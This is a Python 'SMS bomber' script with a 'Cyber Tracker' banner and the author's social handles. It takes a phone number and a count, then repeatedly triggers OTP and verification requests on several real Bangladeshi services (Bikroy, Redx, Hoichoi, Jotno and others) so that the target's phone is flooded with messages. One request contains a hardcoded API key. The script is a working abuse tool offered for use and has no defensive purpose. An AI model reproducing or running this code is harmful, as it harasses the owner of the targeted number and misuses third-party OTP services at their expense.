import os
import sys
import time

os.system("clear")

print("\n\n\n")
ab= "\033[96m        System Loading..."
for c in ab:
    sys.stdout.write(c)
    sys.stdout.flush()
    time.sleep(0.1)
print("\n\n\n")

time.sleep(2)
os.system("clear")
print("\n\n")
ab= "\033[91m    Successfully \033[92mLoaded\n"
for c in ab:
    sys.stdout.write(c)
    sys.stdout.flush()
    time.sleep(0.1)
name = input("\033[93m    Your Name: ")

ab= "\033[95m    Hey "+name+", \033[94m Be Ethical..."
for c in ab:
    sys.stdout.write(c)
    sys.stdout.flush()
    time.sleep(0.1)
print("\n\n")
time.sleep(2)
os.system("clear")

print("""\033[92m

   _____   _____ ___ ___   _____ ___    _   ___ _  _____ ___ 
  / __\\ \\/ / _ ) __| _ \\ |_   _| _ \\  /_\\ / __| |/ / __| _ \\
 | (__ \\ V /| _ \ _||   /   | | |   / / _ \\ (__| ' <| _||   /
  \\___| |_| |___/___|_|_\\   |_| |_|_\\/_/ \\_\\___|_|\\_\___|_|_\\
                                                             

\033[94m================================
\033[95mOwner    : PYTHON -X
Telegram : Cyber Tracker
Facebook : MOHAMMAD ABDULLAH
Page     : Cyber Tracker
Gorup    : Cyber Tracker
GitHub   : PYTHON-X49
\033[94m================================
""")
print("SMS BOMBER TOOL'S")
import requests
import time

num = input("Enter Your Number: ")
amt = int(input("Enter Your Amount: "))

sent = 0

while sent < amt:
    # Bikroy
    try:
        r = requests.get(f"https://bikroy.com/data/phone_number_login/verifications/phone_login?phone={num}", timeout=10)
        if r.status_code == 200:
            sent += 1
            print(f"{sent}. SMS SENT (Bikroy)")
        else:
            print(f"Bikroy Error: Status code {r.status_code}")
    except Exception as e:
        print(f"Bikroy Error: {e}")

    # Iqra-live
    try:
        r = requests.get(f"https://apibeta.iqra-live.com/api/v2/sent-otp/{num}", timeout=10)
        if r.status_code == 200:
            sent += 1
            print(f"{sent}. SMS SENT (Iqra-live)")
        else:
            print(f"Iqra-live Error: Status code {r.status_code}")
    except Exception as e:
        print(f"Iqra-live Error: {e}")

    # E-Courier
    try:
        headers = {
            'User-Agent': 'Mozilla/5.0',
            'Referer': 'https://ecourier.com.bd/'
        }
        params = {'mobile': num}
        r = requests.get('https://backoffice.ecourier.com.bd/api/web/individual-send-otp',
                         params=params, headers=headers, timeout=10)
        if r.status_code == 200:
            sent += 1
            print(f"{sent}. SMS SENT (E-Courier)")
        else:
            print(f"E-Courier Error: Status code {r.status_code}")
    except Exception as e:
        print(f"E-Courier Error: {e}")

    # Quizgiri
    try:
        headers = {
            'Content-type': 'application/json',
            'x-api-key': 'gYsiNSVBDuCt8yMUXpF06iQ1eDrMGv6G'
        }
        json_data = {
            'phone': num,
            'country_code': '+88',
            'fcm_token': None
        }
        r = requests.post('https://developer.quizgiri.xyz/api/v2.0/send-otp',
                          headers=headers, json=json_data, timeout=10)
        if r.status_code == 200:
            sent += 1
            print(f"{sent}. SMS SENT (Quizgiri)")
        else:
            print(f"Quizgiri Error: Status code {r.status_code} - {r.text}")
    except Exception as e:
        print(f"Quizgiri Error: {e}")

    # Redx
    try:
        headers = {
            'Content-type': 'application/json',
            'User-Agent': 'Mozilla/5.0'
        }
        json_data = {'phoneNumber': num}
        r = requests.post('https://api.redx.com.bd/v1/merchant/registration/generate-registration-otp',
                          headers=headers, json=json_data, timeout=10)
        if r.status_code == 200:
            sent += 1
            print(f"{sent}. SMS SENT (Redx)")
        else:
            print(f"Redx Error: Status code {r.status_code}")
    except Exception as e:
        print(f"Redx Error: {e}")

    # Hoichoi
    try:
        phone_num = num if num.startswith("+88") else "+88" + num

        headers = {
            'Content-type': 'application/json',
            'User-Agent': 'Mozilla/5.0'
        }
        json_data = {'phoneNumber': phone_num}
        r = requests.post('https://prod-api.hoichoi.dev/core/api/v1/auth/signinup/code/resend',
                          headers=headers, json=json_data, timeout=10)
        if r.status_code == 200:
            sent += 1
            print(f"{sent}. SMS SENT (Hoichoi)")
        else:
            print(f"Hoichoi Error: Status code {r.status_code}")
    except Exception as e:
        print(f"Hoichoi Error: {e}")

    # Jotno
    try:
        headers = {
            'Content-type': 'application/json',
            'x-request-source': 'web'
        }
        json_data = {
            'userType': 'CONSUMER',
            'username': num,
            'apiKey': 'demo'
        }
        r = requests.post('https://gw.jotno.net/auth/login/token',
                          headers=headers, json=json_data, timeout=10)
        if r.status_code == 200:
            sent += 1
            print(f"{sent}. SMS SENT (Jotno)")
        else:
            print(f"Jotno Error: Status code {r.status_code}")
    except Exception as e:
        print(f"Jotno Error: {e}")

    # Quizbd
    try:
        headers = {
            'Content-Type': 'application/x-www-form-urlencoded',
            'User-Agent': 'Mozilla/5.0'
        }
        data = {
            'bundleId': '1025',
            'campaign': '',
            'userNumber': num,
            '_token': 'demo'
        }
        r = requests.post('https://pay.quizbd.app/send-otp',
                          headers=headers, data=data, timeout=10)
        if r.status_code == 200:
            sent += 1
            print(f"{sent}. SMS SENT (Quizbd)")
        else:
            print(f"Quizbd Error: Status code {r.status_code}")
    except Exception as e:
        print(f"Quizbd Error: {e}")

    time.sleep(1)

print("Done Sending SMS.")